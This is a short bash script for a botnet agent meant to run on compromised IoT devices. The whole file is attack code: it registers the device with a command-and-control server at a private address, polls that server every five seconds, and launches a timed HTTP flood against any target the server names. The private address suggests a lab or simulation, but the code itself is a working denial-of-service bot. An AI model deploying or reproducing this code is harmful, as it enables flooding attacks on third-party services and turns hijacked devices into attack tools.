#!/bin/bash
# Bot agent — deployed to compromised IoT devices
# Registers with C2 and executes received commands

C2_SERVER="172.20.0.20:8080"
DEVICE_ID=$(hostname)
DEVICE_TYPE="iot-device"

echo "[*] Bot agent starting on $DEVICE_ID"

# Register with C2
curl -s -X POST http://$C2_SERVER/register \
    -H "Content-Type: application/json" \
    -d "{\"id\": \"$DEVICE_ID\", \"device_type\": \"$DEVICE_TYPE\"}"

echo "[+] Registered with C2 at $C2_SERVER"

# Main loop — poll C2 for commands every 5 seconds
while true; do
    RESPONSE=$(curl -s "http://$C2_SERVER/cmd?id=$DEVICE_ID")
    CMD=$(echo $RESPONSE | python3 -c "import sys,json; print(json.load(sys.stdin).get('cmd','idle'))")
    TARGET=$(echo $RESPONSE | python3 -c "import sys,json; print(json.load(sys.stdin).get('target',''))")
    DURATION=$(echo $RESPONSE | python3 -c "import sys,json; print(json.load(sys.stdin).get('duration',30))")

    if [ "$CMD" = "flood" ] && [ -n "$TARGET" ]; then
        echo "[*] Executing flood attack on $TARGET for ${DURATION}s"
        timeout $DURATION bash -c "while true; do curl -s http://$TARGET/ > /dev/null 2>&1; done" &
    elif [ "$CMD" = "stop" ]; then
        echo "[*] Stopping all attacks"
        pkill -f "curl -s http"
    elif [ "$CMD" = "idle" ]; then
        echo "[.] Idle — waiting for command"
    fi

    sleep 5
done
